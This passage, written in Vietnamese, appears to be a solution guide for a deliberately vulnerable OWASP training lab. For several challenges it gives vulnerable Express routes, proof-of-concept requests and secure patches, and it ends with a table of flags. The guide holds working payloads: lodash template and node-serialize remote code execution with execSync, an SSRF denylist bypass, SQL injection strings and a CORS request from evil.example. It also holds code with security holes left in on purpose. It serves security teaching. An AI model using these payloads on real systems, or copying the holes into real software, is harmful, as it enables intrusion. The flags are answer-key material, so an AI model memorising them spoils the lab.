  res.json({ message: `Added "${item}" to cart`, cart: s.items, state: { paid: s.paid } });
});

router.post('/payment/authorize', (req, res) => {
  const { sessionId = 'default' } = req.body || {};
  const s = getSession(sessionId);
  s.paid = true;
  res.json({ message: 'Payment authorized', state: { paid: s.paid } });
});

// VULNERABLE: confirms the order without checking s.paid.
router.post('/order/confirm', (req, res) => {
  const { sessionId = 'default' } = req.body || {};
  const s = getSession(sessionId);

  if (s.items.length === 0) {
    return res.status(400).json({ error: 'Cart is empty — add an item first.' });
  }

  // The missing guard that SHOULD be here:
  //   if (!s.paid) return res.status(402).json({ error: 'Payment required' });

  s.confirmed = true;
  const skippedPayment = !s.paid;
  res.json({
    message: `Order confirmed and shipped: ${s.items.join(', ')}`,
    paid: s.paid,
    flag: skippedPayment ? FLAGS['a04-workflow-bypass'] : undefined,
    note: skippedPayment
      ? 'You confirmed a shipped order without ever paying.'
      : 'You paid first — now try the same flow but SKIP /payment/authorize.',
  });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Thêm hàng vào giỏ
POST /api/challenges/a04-workflow-bypass/cart/add
Body:
{
  "sessionId": "sess-1",
  "item": "VulnLab Pro License"
}

# 2. Xác nhận đơn (bỏ qua thanh toán)
POST /api/challenges/a04-workflow-bypass/order/confirm
Body:
{
  "sessionId": "sess-1"
}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Server lưu state theo session (items, paid, confirmed) nhưng /order/confirm chỉ kiểm tra giỏ có hàng, KHÔNG kiểm tra s.paid === true. Gọi thẳng /order/confirm sau /cart/add sẽ "ship" đơn mà chưa thanh toán — lỗi thiết kế do thiếu máy trạng thái (state machine) ràng buộc thứ tự bước. Cách sửa: ép buộc chuyển trạng thái hợp lệ ở server (chỉ cho confirm khi paid=true), không tin thứ tự/call do client tự điều khiển.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Cưỡng chế máy trạng thái Server-Side State Machine):
router.post('/order/confirm', (req, res) => {
  const s = getSession(req.body?.sessionId);
  if (s.items.length === 0) return res.status(400).json({ error: 'Cart is empty' });
  if (s.paid !== true) {
    return res.status(402).json({ error: 'Payment required before order confirmation' });
  }
  s.confirmed = true;
  res.json({ message: 'Order confirmed', paid: true });
});
```

</details>

#### 3.1.8. [A05 · Hard] CORS sai cấu hình — phản chiếu Origin kèm credentials (`a05-cors-misconfig`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a05-cors-misconfig.js` (Mount prefix: `/api/challenges/a05-cors-misconfig`)
- **Kịch bản:** API /account-data trả dữ liệu nhạy cảm và đặt header CORS bằng cách PHẢN CHIẾU nguyên Origin của request, kèm Access-Control-Allow-Credentials: true. Tổ hợp này khiến bất kỳ website nào nạn nhân ghé cũng có thể gọi kèm cookie và đọc được response. Hãy chứng minh bằng một Origin do bạn kiểm soát.
- **Flag mục tiêu:** `FLAG{a05_reflected_origin_cors_with_credentials}`

**Các bước thực hiện PoC:**
1. GET /account-data với header Origin: https://evil.example.
2. Quan sát server phản chiếu đúng Origin đó vào Access-Control-Allow-Origin.

<details>
<summary><b>Xem Mã nguồn lỗi (a05-cors-misconfig.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a05-cors-misconfig.js`):**
```javascript
const express = require('express');
const { FLAGS } = require('../flags');

const router = express.Router();

const TRUSTED_ORIGIN = 'http://localhost:5173';

router.get('/account-data', (req, res) => {
  // Browsers forbid JS fetch() from setting a custom `Origin` header, so the
  // in-app HTTP console forwards a user-typed Origin as `x-simulated-origin`
  // (while curl / Burp / real cross-origin pages send `Origin` directly).
  const simulatedOrigin = req.headers['x-simulated-origin'];
  const origin = simulatedOrigin || req.headers.origin;

  // VULNERABLE: reflect ANY origin and allow credentials. A correct config
  // would allowlist specific origins and never reflect arbitrary ones while
  // credentials are enabled.
  if (origin) {
    if (!simulatedOrigin) {
      res.set('Access-Control-Allow-Origin', origin);
      res.set('Access-Control-Allow-Credentials', 'true');
      res.set('Vary', 'Origin');
    } else {
      // Keep browser transport CORS intact for the local UI while exposing the
      // reflected value for inspection.
      res.set('X-Reflected-Allow-Origin', origin);
      res.set('Access-Control-Expose-Headers', 'X-Reflected-Allow-Origin');
    }
  }

  const crossOrigin = Boolean(origin) && origin !== TRUSTED_ORIGIN;
  res.json({
    accountData: { user: 'alice', email: 'alice@vulnlab.local', balance: 250.0 },
    reflectedAllowOrigin: origin || '(none)',
    allowCredentials: Boolean(origin),
    flag: crossOrigin ? FLAGS['a05-cors-misconfig'] : undefined,
    note: crossOrigin
      ? 'The server reflected your cross-origin value AND allowed credentials — any site could read this.'
      : 'Set an Origin header to a site you do not control (e.g. https://evil.example) and watch it get reflected.',
  });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# Gửi Origin của attacker
GET /api/challenges/a05-cors-misconfig/account-data
Headers: {"Origin": "https://evil.example"}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Server lấy header Origin của client rồi đặt thẳng vào Access-Control-Allow-Origin, đồng thời bật Allow-Credentials: true. Phản chiếu Origin tuỳ ý + cho phép credentials nghĩa là một trang web độc hại có thể gửi request kèm cookie của nạn nhân và đọc dữ liệu trả về — phá vỡ same-origin policy. Cách sửa: allowlist cứng các origin tin cậy, không bao giờ phản chiếu Origin bừa khi Allow-Credentials bật, và cân nhắc tách endpoint nhạy cảm khỏi CORS.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Kiểm tra Origin theo danh sách trắng tuyệt đối khi bật Credentials):
const ALLOWED_ORIGINS = new Set(['http://localhost:5173']);
router.get('/account-data', (req, res) => {
  const origin = req.headers.origin;
  if (origin && ALLOWED_ORIGINS.has(origin)) {
    res.set('Access-Control-Allow-Origin', origin);
    res.set('Access-Control-Allow-Credentials', 'true');
    res.set('Vary', 'Origin');
  }
  res.json({ accountData: { user: 'alice', balance: 250.0 } });
});
```

</details>

#### 3.1.9. [A06 · Hard] Prototype Pollution qua lodash cũ (CVE) (`a06-prototype-pollution`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a06-prototype-pollution.js` (Mount prefix: `/api/challenges/a06-prototype-pollution`)
- **Kịch bản:** Backend dùng lodash phiên bản 4.17.4 — phiên bản này có lỗ hổng Prototype Pollution đã biết (CVE-2018-3721 / CVE-2019-10744). API /update-profile dùng `_.merge()` để gộp một object cài đặt do client gửi lên vào object mặc định. Hãy khiến Object.prototype toàn cục bị "ô nhiễm" để mọi object mới tạo ra đều tự nhận isAdmin = true.
- **Flag mục tiêu:** `FLAG{a06_vulnerable_lodash_prototype_pollution}`

**Các bước thực hiện PoC:**
1. Chạy `npm audit` trong container backend để tự xác nhận lodash@4.17.4 bị flag CVE (xem README).
2. POST /update-profile với body chứa khoá "__proto__" lồng bên trong "settings".
3. GET /check-admin để kiểm tra xem một object hoàn toàn mới có tự nhiên có isAdmin = true không.

<details>
<summary><b>Xem Mã nguồn lỗi (a06-prototype-pollution.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a06-prototype-pollution.js`):**
```javascript
const express = require('express');
const _ = require('lodash'); // pinned to 4.17.4 on purpose, see package.json
const { FLAGS } = require('../flags');

const router = express.Router();

router.post('/update-profile', (req, res) => {
  const { settings } = req.body || {};
  const defaultProfile = { theme: 'dark', notifications: true };

  // VULNERABLE: merging untrusted JSON with an old lodash lets "__proto__"
  // keys climb onto Object.prototype instead of the target object.
  const merged = _.merge({}, defaultProfile, settings || {});

  res.json({ profile: merged });
});

router.get('/check-admin', (req, res) => {
  // A brand-new, completely unrelated plain object. If Object.prototype was
  // polluted above, it will still show isAdmin === true here.
  const freshObject = {};
  const isAdmin = freshObject.isAdmin === true;
  res.json({
    freshObjectIsAdmin: isAdmin,
    flag: isAdmin ? FLAGS['a06-prototype-pollution'] : undefined,
  });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Payload prototype pollution
POST /api/challenges/a06-prototype-pollution/update-profile
Body:
{
  "settings": {}
}

# 2. Kiểm tra prototype đã bị ô nhiễm chưa
GET /api/challenges/a06-prototype-pollution/check-admin
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> lodash < 4.17.11 có lỗ hổng khiến `_.merge`/`_.mergeWith`/`_.defaultsDeep` không lọc khoá "__proto__", cho phép khoá này ghi thẳng lên Object.prototype thay vì lên object đích. Payload `{"settings": {"__proto__": {"isAdmin": true}}}` khiến MỌI object literal `{}` được tạo ra sau đó trong tiến trình Node đều thừa hưởng `isAdmin: true` — kể cả object hoàn toàn không liên quan trong /check-admin. Đây là lý do các thư viện cũ có CVE công khai rất nguy hiểm: exploit thường có sẵn công khai. Cách sửa: nâng cấp lodash lên bản vá (>=4.17.21), hoặc dùng Object.create(null)/Map thay vì object literal cho dữ liệu không tin cậy, và chạy `npm audit`/Dependabot định kỳ.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Nâng cấp lodash >= 4.17.21 + Loại bỏ khóa nguyên mẫu nguy hiểm):
function sanitizeObject(obj) {
  if (!obj || typeof obj !== 'object') return {};
  const clean = Object.create(null);
  for (const [k, v] of Object.entries(obj)) {
    if (k === '__proto__' || k === 'constructor' || k === 'prototype') continue;
    clean[k] = typeof v === 'object' && v !== null ? sanitizeObject(v) : v;
  }
  return clean;
}
```

</details>

#### 3.1.10. [A06 · Medium] Lodash template injection -> RCE (`a06-lodash-template-rce`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a06-lodash-template-rce.js` (Mount prefix: `/api/challenges/a06-lodash-template-rce`)
- **Kịch bản:** API /render đưa thẳng chuỗi template của người dùng vào _.template() của lodash — hàm này BIÊN DỊCH chuỗi thành JavaScript rồi chạy. Với template do attacker kiểm soát, đây là SSTI dẫn tới RCE. Hãy đọc file flag tại /app/flags/a06-lodash-template-rce.txt.
- **Flag mục tiêu:** `FLAG{a06_lodash_template_injection_rce}`

**Các bước thực hiện PoC:**
1. POST /render với template chứa biểu thức <%= ... %> gọi child_process.
2. Thực thi: cat /app/flags/a06-lodash-template-rce.txt.

<details>
<summary><b>Xem Mã nguồn lỗi (a06-lodash-template-rce.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a06-lodash-template-rce.js`):**
```javascript
const express = require('express');
const _ = require('lodash');
const { FLAGS } = require('../flags');

const router = express.Router();

router.post('/render', (req, res) => {
  const { template = '', data = {} } = req.body || {};
  if (!template) return res.status(400).json({ error: 'template is required' });

  try {
    // VULNERABLE: compiling+running untrusted template source.
    const compiled = _.template(template);
    const output = compiled(data);
    const gotFlag = typeof output === 'string' && output.includes(FLAGS['a06-lodash-template-rce']);
    res.json({ output, flag: gotFlag ? FLAGS['a06-lodash-template-rce'] : undefined });
  } catch (err) {
    res.status(500).json({ error: 'Template render failed', detail: err.message });
  }
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# Template injection đọc flag
POST /api/challenges/a06-lodash-template-rce/render
Body:
{
  "template": "<%= global.process.mainModule.require('child_process').execSync('cat /app/flags/a06-lodash-template-rce.txt') %>"
}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Truyền chuỗi template không tin cậy vào _.template() khiến lodash biên dịch + chạy nó như JavaScript (server-side template injection). Payload <%= global.process.mainModule.require('child_process').execSync('cat ...') %> thực thi lệnh và trả nội dung flag. Việc pin lodash cũ (4.17.4) càng nhấn mạnh rủi ro dùng thành phần lỗi thời + API nguy hiểm. Cách sửa: không bao giờ đưa template do người dùng kiểm soát vào engine; nếu cần, dùng sandbox/engine logic-less và cập nhật thư viện.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Không bao giờ biên dịch chuỗi Template do người dùng cung cấp):
// Cố định mẫu hiển thị ở phía máy chủ và chỉ điền dữ liệu đã thoát ký tự (HTML-escaped):
const SAFE_TEMPLATES = {
  greeting: 'Xin chào, {{name}}! Vai trò hiện tại: {{role}}.',
};
function renderSafe(templateKey, data) {
  const tpl = SAFE_TEMPLATES[templateKey] || SAFE_TEMPLATES.greeting;
  return tpl.replace(/\{\{(\w+)\}\}/g, (_, key) => escapeHtml(String(data[key] ?? '')));
}
```

</details>

#### 3.1.11. [A08 · Hard] Insecure Deserialization -> RCE (`a08-insecure-deserialization`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a08-insecure-deserialization.js` (Mount prefix: `/api/challenges/a08-insecure-deserialization`)
- **Kịch bản:** API /profile nhận một chuỗi "profile" đã serialize và deserialize nó bằng thư viện node-serialize — không có bất kỳ kiểm tra chữ ký/toàn vẹn nào trước khi tin tưởng dữ liệu. Thư viện này có lỗ hổng công khai (CVE-2017-5941): nó sẽ eval() bất kỳ giá trị nào có dạng đặc biệt như một hàm JS sống. Hãy dùng nó để thực thi lệnh và đọc file flag.
- **Flag mục tiêu:** `FLAG{a08_node_serialize_rce_pwned}`

**Các bước thực hiện PoC:**
1. Tạo payload dạng: {"rce":"_$$ND_FUNC$$_function(){return require('child_process').execSync('cat /app/flags/a08-insecure-deserialization.txt').toString();}()"}
2. Gửi TOÀN BỘ object trên dưới dạng CHUỖI (đã JSON.stringify) vào trường "profile" của request.

<details>
<summary><b>Xem Mã nguồn lỗi (a08-insecure-deserialization.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a08-insecure-deserialization.js`):**
```javascript
const express = require('express');
const serialize = require('node-serialize'); // pinned to 0.0.4, see package.json
const { FLAGS } = require('../flags');

const router = express.Router();

router.post('/profile', (req, res) => {
  const { profile } = req.body || {};
  if (!profile || typeof profile !== 'string') {
    return res.status(400).json({ error: 'profile (a serialized string) is required' });
  }

  try {
    // VULNERABLE: no integrity check (e.g. HMAC signature) on `profile`
    // before trusting and deserializing it.
    const obj = serialize.unserialize(profile);
    const dump = JSON.stringify(obj);
    const gotFlag = dump.includes(FLAGS['a08-insecure-deserialization']);
    res.json({ received: obj, flag: gotFlag ? FLAGS['a08-insecure-deserialization'] : undefined });
  } catch (err) {
    res.status(400).json({ error: 'Deserialization failed', detail: err.message });
  }
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# RCE payload — đọc file flag
POST /api/challenges/a08-insecure-deserialization/profile
Body:
{
  "profile": "{\"rce\":\"_$$ND_FUNC$$_function(){return require('child_process').execSync('cat /app/flags/a08-insecure-deserialization.txt').toString();}()\"}"
}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> node-serialize@0.0.4 (CVE-2017-5941) coi mọi chuỗi khớp pattern `_$$ND_FUNC$$_<code>` là một hàm JavaScript sống và dùng eval() để khôi phục + gọi nó ngay trong lúc unserialize — bất kể dữ liệu đến từ đâu. Vì server không hề ký (HMAC) hay xác minh tính toàn vẹn của chuỗi 'profile' trước khi tin tưởng nó (đúng bản chất A08: Software and Data Integrity Failures), attacker có toàn quyền thực thi mã trên server. Cách sửa: không bao giờ dùng node-serialize (hoặc bất kỳ cơ chế deserialize cho phép eval) với dữ liệu không tin cậy; nếu cần serialize, dùng JSON thuần + ký (sign) dữ liệu và xác minh chữ ký trước khi deserialize.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Loại bỏ node-serialize; dùng JSON.parse chuẩn + Xác thực chữ ký HMAC):
router.post('/profile', (req, res) => {
  const { payload, signature } = req.body || {};
  const expectedSig = crypto.createHmac('sha256', SERVER_HMAC_KEY).update(payload).digest('hex');
  if (!crypto.timingSafeEqual(Buffer.from(signature, 'hex'), Buffer.from(expectedSig, 'hex'))) {
    return res.status(401).json({ error: 'Invalid data integrity signature' });
  }
  const safeObj = JSON.parse(payload); // JSON thuần không bao giờ thực thi hàm JavaScript
  res.json({ received: safeObj });
});
```

</details>

#### 3.1.12. [A10 · Hard] Vượt denylist SSRF bằng biến thể địa chỉ IP (`a10-ssrf-filter-bypass`)

- **Tệp nguồn lỗ hổng:** `backend/src/routes/a10-ssrf-filter-bypass.js` (Mount prefix: `/api/challenges/a10-ssrf-filter-bypass`)
- **Kịch bản:** API /fetch-safe cố chặn SSRF bằng denylist chuỗi: từ chối host chứa "localhost", "127.0.0.1" hoặc "internal-service". Nhưng denylist chuỗi rất dễ vượt vì nhiều cách viết host đều trỏ về loopback: http://0.0.0.0:5000 hoặc http://127.0.0.2:5000 (vẫn là 127.0.0.0/8 nhưng khác chuỗi "127.0.0.1"). Hãy chạm tới /internal/admin dù có bộ lọc.
- **Flag mục tiêu:** `FLAG{a10_denylist_bypass_via_ip_obfuscation}`

**Các bước thực hiện PoC:**
1. Thử url = http://127.0.0.1:5000/... -> bị chặn.
2. Dùng biến thể: http://0.0.0.0:5000/.../internal/admin hoặc http://127.0.0.2:5000/.../internal/admin.

<details>
<summary><b>Xem Mã nguồn lỗi (a10-ssrf-filter-bypass.js), Gói tin HTTP PoC & Bản vá Secure Coding</b></summary>

**1. Mã nguồn Backend chứa lỗ hổng (`backend/src/routes/a10-ssrf-filter-bypass.js`):**
```javascript
const express = require('express');
const { FLAGS } = require('../flags');

const router = express.Router();

function isLoopback(req) {
  const ip = req.socket?.remoteAddress || '';
  return ip === '::1' || ip.startsWith('127.') || ip.startsWith('::ffff:127.');
}

// VULNERABLE: blocklist of literal substrings — misses equivalent host forms.
const BLOCKED = ['localhost', '127.0.0.1', 'internal-service'];

router.post('/fetch-safe', async (req, res) => {
  const { url } = req.body || {};
  if (!url) return res.status(400).json({ error: 'url is required' });

  let host = '';
  try {
    host = new URL(url).hostname.toLowerCase();
  } catch (err) {
    return res.status(400).json({ error: 'Invalid URL', detail: err.message });
  }

  if (BLOCKED.some((b) => host.includes(b))) {
    return res.status(403).json({ error: `Blocked host "${host}" (SSRF denylist).`, blockedList: BLOCKED });
  }

  try {
    const upstream = await fetch(url, { redirect: 'follow', signal: AbortSignal.timeout(5000) });
    const text = await upstream.text();
    const gotFlag = text.includes(FLAGS['a10-ssrf-filter-bypass']);
    res.json({ requestedUrl: url, resolvedHost: host, status: upstream.status, bodyPreview: text.slice(0, 2000), flag: gotFlag ? FLAGS['a10-ssrf-filter-bypass'] : undefined });
  } catch (err) {
    res.status(502).json({ error: 'Upstream fetch failed', detail: err.message });
  }
});

router.get('/internal/admin', (req, res) => {
  if (!isLoopback(req)) {
    return res.status(403).json({ error: 'Internal endpoint: loopback clients only.', seenRemote: req.socket?.remoteAddress });
  }
  res.json({ internalAdmin: { pendingApprovals: 2 }, flag: FLAGS['a10-ssrf-filter-bypass'] });
});

module.exports = router;
```

**2. Gói tin HTTP PoC thực nghiệm:**
```http
# 1. Thử 127.0.0.1 (bị chặn)
POST /api/challenges/a10-ssrf-filter-bypass/fetch-safe
Body:
{
  "url": "http://127.0.0.1:5000/api/challenges/a10-ssrf-filter-bypass/internal/admin"
}

# 2. Bypass bằng 0.0.0.0
POST /api/challenges/a10-ssrf-filter-bypass/fetch-safe
Body:
{
  "url": "http://0.0.0.0:5000/api/challenges/a10-ssrf-filter-bypass/internal/admin"
}
```

**3. Phân tích Root Cause & Khuyến nghị khắc phục:**
> Denylist chuỗi (localhost/127.0.0.1/internal-service) bỏ sót các cách viết tương đương trỏ về loopback: http://0.0.0.0:5000 (Linux connect() coi như localhost) hoặc http://127.0.0.2:5000 (vẫn 127.0.0.0/8 nhưng khác chuỗi bị chặn). Request tới /internal/admin vì thế vẫn xuất phát từ loopback và qua được kiểm tra. Bài học: denylist dựa trên chuỗi gần như luôn bị bypass. Cách sửa: dùng allowlist, phân giải DNS rồi kiểm tra IP đích có nằm trong dải nội bộ/loopback/link-local hay không (sau khi resolve), và chặn redirect tới nội bộ.

**4. Bản vá Secure Coding đề xuất:**
```javascript
// BẢN VÁ AN TOÀN (Allowlist Hostname + Phân giải DNS kiểm tra dải CIDR Nội bộ/Loopback):
const dns = require('dns').promises;
const ipaddr = require('ipaddr.js');
async function assertPublicTarget(rawUrl) {
  const parsed = new URL(rawUrl);
  if (!['http:', 'https:'].includes(parsed.protocol)) throw new Error('Invalid scheme');
  const records = await dns.lookup(parsed.hostname, { all: true });
  for (const { address } of records) {
    const range = ipaddr.parse(address).range();
    if (range !== 'unicast') throw new Error(`Blocked internal/reserved IP range: ${range}`);
  }
  // Khi gọi fetch: đặt redirect: 'manual' để chống bypass qua Open Redirect
}
```

</details>

### 3.2. Bảng tra cứu toàn diện 34/34 bài thử thách, Endpoint PoC và Mã Flag

| # | OWASP & Độ khó | Tên thử thách (`challengeId`) | Endpoint mặc định | Tóm tắt quy trình PoC | Mã Flag xác thực |
| :-: | :---: | :--- | :--- | :--- | :--- |
| 1 | **A01**<br>*(Easy)* | **IDOR — Xem đơn hàng của người khác**<br>`a01-idor` | `POST /api/challenges/a01-idor/login` | POST /login với alice/alice123 để lấy JWT token. → Thêm header Authorization: Bearer <token>, gọi GET /orders/1 (hoặc ID đơn của chính bạn). → Đổi số ID sang các giá trị khác (1, 2, 3, ...) và quan sát response. | `FLAG{a01_idor_peek_at_others_orders}` |
| 2 | **A01**<br>*(Easy)* | **Truy cập trang Admin dù là User thường**<br>`a01-broken-access` | `POST /api/challenges/a01-broken-access/login` | POST /login với alice/alice123 để lấy JWT token (role: user). → Gọi GET /admin/stats kèm Authorization: Bearer <token>. | `FLAG{a01_missing_function_level_access_control}` |
| 3 | **A01**<br>*(Medium)* | **Mass Assignment — Tự nâng quyền thành admin**<br>`a01-mass-assignment` | `POST /api/challenges/a01-mass-assignment/update-profile` | GET /me để xem account hiện tại (role: user). → POST /update-profile với body có thêm trường "role": "admin". → GET /me lại để xác nhận role đã thành admin. | `FLAG{a01_mass_assignment_role_escalation}` |
| 4 | **A01**<br>*(Hard)* | **Giả mạo X-Forwarded-For để vào endpoint nội bộ**<br>`a01-header-spoof-admin` | `GET /api/challenges/a01-header-spoof-admin/admin/metrics` | Gọi GET /admin/metrics bình thường -> bị 403, server báo "seenClientIp". → Gửi lại kèm header X-Forwarded-For: 127.0.0.1. | `FLAG{a01_trusting_x_forwarded_for_header}` |
| 5 | **A02**<br>*(Medium)* | **Dump & bẻ khoá mật khẩu MD5 không salt**<br>`a02-crypto-md5` | `GET /api/challenges/a02-crypto-md5/users-dump` | GET /users-dump để lấy danh sách username + password_md5. → Copy hash MD5 của "legacy_admin" và tra/bẻ khoá offline (CrackStation.net hoặc hashcat -m 0). → POST /verify với username=legacy_admin và mật khẩu vừa bẻ được. | `FLAG{a02_md5_no_salt_is_not_hashing}` |
| 6 | **A02**<br>*(Medium)* | **Giả mạo JWT bằng secret yếu**<br>`a02-jwt-weak-secret` | `GET /api/challenges/a02-jwt-weak-secret/admin/whoami` | Tìm secret dùng để ký JWT của route này (xem source hoặc brute-force bằng jwt_tool/hashcat -m 16500). → Dùng jwt.io (hoặc thư viện jsonwebtoken) tự tạo token mới với payload {"role":"admin", "username":"forged-admin"}, ký bằng secret vừa tìm được. → Gọi GET /admin/whoami với header Authorization: Bearer <token vừa tạo>. | `FLAG{a02_jwt_secret_bruteforced_forged_admin}` |
| 7 | **A02**<br>*(Easy)* | **Base64 không phải mã hoá — sửa token để thành admin**<br>`a02-base64-token` | `GET /api/challenges/a02-base64-token/login` | GET /login để lấy token (base64). → Base64-decode token -> sửa "role":"user" thành "role":"admin" -> base64-encode lại. → GET /account với header X-Session-Token: <token đã sửa>. | `FLAG{a02_base64_is_not_encryption}` |
| 8 | **A02**<br>*(Hard)* | **IV tĩnh + thiếu MAC — bit-flip token AES-CTR**<br>`a02-cipher-bitflip` | `GET /api/challenges/a02-cipher-bitflip/token` | GET /token để lấy token hex + biết plaintextFormat = "role=guest&id=10". → Lật 5 byte role (offset 5..9): cipher[i] ^= guest[i] ^ admin[i]. Viết script nhỏ (Node/Python) ở hex. → POST /account với token hex đã sửa. | `FLAG{a02_static_iv_ctr_bitflip_forged_admin}` |
| 9 | **A03**<br>*(Easy)* | **SQL Injection — Bypass đăng nhập**<br>`a03-sqli-login` | `POST /api/challenges/a03-sqli-login/login` | Thử username = admin' -- và password để trống (hoặc bất kỳ giá trị nào). → Quan sát trường "queryExecuted" trong response để hiểu câu SQL thực sự đã chạy. | `FLAG{a03_sqli_auth_bypass_classic}` |
| 10 | **A03**<br>*(Easy)* | **Command Injection — Tính năng Ping**<br>`a03-cmd-injection` | `POST /api/challenges/a03-cmd-injection/ping` | Gửi host bình thường trước (vd 127.0.0.1) để thấy hành vi gốc. → Chèn thêm một lệnh khác bằng ; && hoặc \| phía sau host. → Đọc file flag tại /app/flags/a03-cmd-injection.txt. | `FLAG{a03_command_injection_via_ping}` |
| 11 | **A03**<br>*(Medium)* | **UNION-based SQLi — Rút dữ liệu bảng bí mật**<br>`a03-sqli-union` | `GET /api/challenges/a03-sqli-union/product-search?q=zzz' UNION SELECT id, secret, 0 FROM app_secrets--` | GET /product-search?q=mug để xem hành vi gốc. → Dùng UNION: q = zzz' UNION SELECT id, secret, 0 FROM app_secrets WHERE name='a03-union'--  → Đọc flag trong cột "name" của kết quả. | `FLAG{a03_union_based_sqli_data_exfiltration}` |
| 12 | **A03**<br>*(Hard)* | **Blind Boolean SQLi — Trích flag từng ký tự**<br>`a03-sqli-blind` | `GET /api/challenges/a03-sqli-blind/check-username?u=alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70--` | GET /check-username?u=alice -> {exists:true} (alice tồn tại). → Chèn điều kiện: u = alice' AND (SELECT ascii(substring(secret,1,1)) FROM app_secrets WHERE name='a03-blind')=70--  → Tự động hoá: với mỗi vị trí, nhị phân/tuyến tính dò mã ASCII cho tới khi exists=true; ghép lại thành flag. | `FLAG{a03_blind_boolean_sqli_char_by_char}` |
| 13 | **A04**<br>*(Medium)* | **Brute-force mã OTP quên mật khẩu**<br>`a04-forgot-password-otp` | `POST /api/challenges/a04-forgot-password-otp/request-otp` | POST /request-otp với username=alice để "gửi" một OTP mới. → Viết script thử lần lượt code từ 0000 đến 9999 vào /verify-otp cho tới khi được chấp nhận. | `FLAG{a04_otp_bruteforce_no_rate_limit}` |
| 14 | **A04**<br>*(Medium)* | **Lỗi logic nghiệp vụ — Số lượng âm**<br>`a04-negative-quantity` | `GET /api/challenges/a04-negative-quantity/products` | GET /products để xem danh sách sản phẩm, giá, và số dư hiện tại. → POST /purchase với một productId và quantity là số âm lớn. → Kiểm tra lại /products để xem số dư mới. | `FLAG{a04_negative_quantity_business_logic}` |
| 15 | **A04**<br>*(Easy)* | **Giá do client quyết định — mua Pro License giá 0đ**<br>`a04-price-tampering` | `POST /api/challenges/a04-price-tampering/checkout` | GET /catalog để xem giá thật. → POST /checkout với productId="pro-license" và price=0 (hoặc bất kỳ giá < 999). | `FLAG{a04_client_controlled_price_tampering}` |
| 16 | **A04**<br>*(Hard)* | **Bỏ qua bước thanh toán trong luồng đặt hàng**<br>`a04-workflow-bypass` | `POST /api/challenges/a04-workflow-bypass/cart/add` | POST /cart/add với sessionId cố định (vd "sess-1"). → Gọi THẲNG /order/confirm với cùng sessionId (không gọi /payment/authorize). | `FLAG{a04_broken_order_workflow_state_machine}` |
| 17 | **A05**<br>*(Easy)* | **Lộ file .env / .git qua static file server**<br>`a05-exposed-env` | `GET /static/.env` | Thử truy cập trực tiếp GET /static/.env → Thử truy cập GET /static/.git/config | `FLAG{a05_dotenv_exposed_via_static_files}` |
| 18 | **A05**<br>*(Medium)* | **Debug mode lộ stack trace & biến môi trường**<br>`a05-debug-stacktrace` | `GET /api/challenges/a05-debug-stacktrace/whoami` | Gọi GET /whoami mà không truyền tham số id. → Hoặc gọi GET /whoami?id=999 (một id không tồn tại). → Quan sát response lỗi — chú ý phần "env". | `FLAG{a05_verbose_stacktrace_leaks_secrets}` |
| 19 | **A05**<br>*(Hard)* | **CORS sai cấu hình — phản chiếu Origin kèm credentials**<br>`a05-cors-misconfig` | `GET /api/challenges/a05-cors-misconfig/account-data` | GET /account-data với header Origin: https://evil.example. → Quan sát server phản chiếu đúng Origin đó vào Access-Control-Allow-Origin. | `FLAG{a05_reflected_origin_cors_with_credentials}` |
| 20 | **A06**<br>*(Hard)* | **Prototype Pollution qua lodash cũ (CVE)**<br>`a06-prototype-pollution` | `POST /api/challenges/a06-prototype-pollution/update-profile` | Chạy `npm audit` trong container backend để tự xác nhận lodash@4.17.4 bị flag CVE (xem README). → POST /update-profile với body chứa khoá "__proto__" lồng bên trong "settings". → GET /check-admin để kiểm tra xem một object hoàn toàn mới có tự nhiên có isAdmin = true không. | `FLAG{a06_vulnerable_lodash_prototype_pollution}` |
| 21 | **A06**<br>*(Easy)* | **Nhận diện CVE đã biết của dependency lộ phiên bản**<br>`a06-cve-identification` | `GET /api/challenges/a06-cve-identification/components` | GET /components để lấy danh sách thành phần + phiên bản. → Tra CVE của node-serialize@0.0.4 (NVD/GitHub Advisories/Snyk) — đây là lỗ hổng cho phép RCE khi deserialize. → POST /verify-cve với component="node-serialize" và cve đúng. | `FLAG{a06_identified_known_cve_in_dependency}` |
| 22 | **A06**<br>*(Medium)* | **Lodash template injection -> RCE**<br>`a06-lodash-template-rce` | `POST /api/challenges/a06-lodash-template-rce/render` | POST /render với template chứa biểu thức <%= ... %> gọi child_process. → Thực thi: cat /app/flags/a06-lodash-template-rce.txt. | `FLAG{a06_lodash_template_injection_rce}` |
